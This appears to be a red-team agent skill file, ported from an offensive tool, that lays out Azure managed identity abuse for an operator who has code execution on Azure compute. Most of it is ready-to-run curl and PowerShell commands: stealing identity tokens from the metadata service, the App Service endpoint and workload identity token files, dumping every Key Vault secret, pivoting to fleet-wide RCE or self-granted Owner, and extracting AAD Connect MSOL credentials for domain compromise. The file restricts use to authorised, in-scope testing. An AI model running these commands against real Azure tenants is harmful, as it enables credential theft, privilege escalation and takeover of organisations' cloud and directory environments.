---
name: Azure managed identity abuse
description: Takes a managed identity token from a VM, App Service or Function and uses it on Azure APIs. Use when you have code execution on Azure compute.
category: Cloud and containers
keywords: [IMDS, "169.254.169.254", Graph, ARM, Key Vault, AAD Connect, MSOL, workload identity]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# Azure managed identity abuse

You have RCE in an Azure compute resource (VM, App Service, Function, AKS, Container Apps). Steal the Managed Identity token and pivot.

## Steal the token

### Linux VM / Container
```bash
TOKEN=$(curl -s -H Metadata:true \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  | jq -r .access_token)
```

### Windows VM
```powershell
$h = @{Metadata="true"}
$r = Invoke-RestMethod -Uri "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" -Headers $h
$TOKEN = $r.access_token
```

### App Service / Function (different endpoint, requires `IDENTITY_HEADER`)
```bash
TOKEN=$(curl -s -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" \
  "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01" \
  | jq -r .access_token)
```

## Common token audiences (`resource` param)

| Audience URL | Use |
|---|---|
| `https://management.azure.com/` | ARM — list/modify Azure resources |
| `https://graph.microsoft.com/` | Microsoft Graph — read directory, mail, groups |
| `https://vault.azure.net` | Key Vault — secrets, keys, certificates |
| `https://storage.azure.com/` | Storage account — blob/queue/file/table |
| `https://database.windows.net/` | Azure SQL |
| `https://servicebus.azure.net/` | Service Bus |

Request one token per audience — the MI assignment determines which work.

## Use the token

```bash
# Enumerate the subscription
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions?api-version=2020-01-01" | jq .

# List Key Vaults (then a VAULT_TOKEN to read secrets)
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://management.azure.com/subscriptions/$SUB/providers/Microsoft.KeyVault/vaults?api-version=2022-07-01"

# Read every secret
VAULT_TOKEN=$(curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" | jq -r .access_token)
curl -s -H "Authorization: Bearer $VAULT_TOKEN" "https://$VAULT_NAME.vault.azure.net/secrets?api-version=7.4" | jq .
```

## Pivot patterns

| MI permission | Pivot to |
|---|---|
| Contributor on subscription | RunCommand on every VM in the sub → fleet-wide RCE |
| KeyVault Reader / Secrets User | Decrypt all stored credentials |
| User Access Administrator | Self-grant Owner role anywhere |
| AAD App Owner | Modify app registration → app-credential persistence |
| Storage Account Contributor | Steal storage keys → SAS tokens (low audit signature) |

## Workload Identity (federated, no client secret)

AKS pods using Workload Identity Federation get a token via projected SA token + STS exchange. Steal the projected token from `/var/run/secrets/azure/tokens/azure-identity-token`, then:

```bash
SATOKEN=$(cat /var/run/secrets/azure/tokens/azure-identity-token)
TOKEN=$(curl -s -X POST "https://login.microsoftonline.com/$TENANT/oauth2/v2.0/token" \
  -d "client_id=$CLIENT_ID&scope=https://management.azure.com/.default&grant_type=client_credentials&client_assertion_type=urn:ietf:params:oauth:client-assertion-type:jwt-bearer&client_assertion=$SATOKEN" | jq -r .access_token)
```

## AAD Connect MSOL (hybrid environments)

On a server running AAD Connect, MSOL_xxxxxxx in local SAM has DCSync rights → full domain compromise. Steal via DPAPI:

```powershell
# Run as SYSTEM on AAD Connect server
$key = (New-Object System.Security.Cryptography.AesManaged).Key
# AADInternals does this end-to-end:
Get-AADIntSyncCredentials      # AADInternals — extracts MSOL creds
```

## References

- MicroBurst (NetSPI), MicroBurst-Cloud (Karl Fosaaen) — Azure-specific tooling
- ROADtools (Dirk-jan) — AAD enumeration without alerts
- DEFCON 30 "Abusing Azure Active Directory" — Andy Robbins
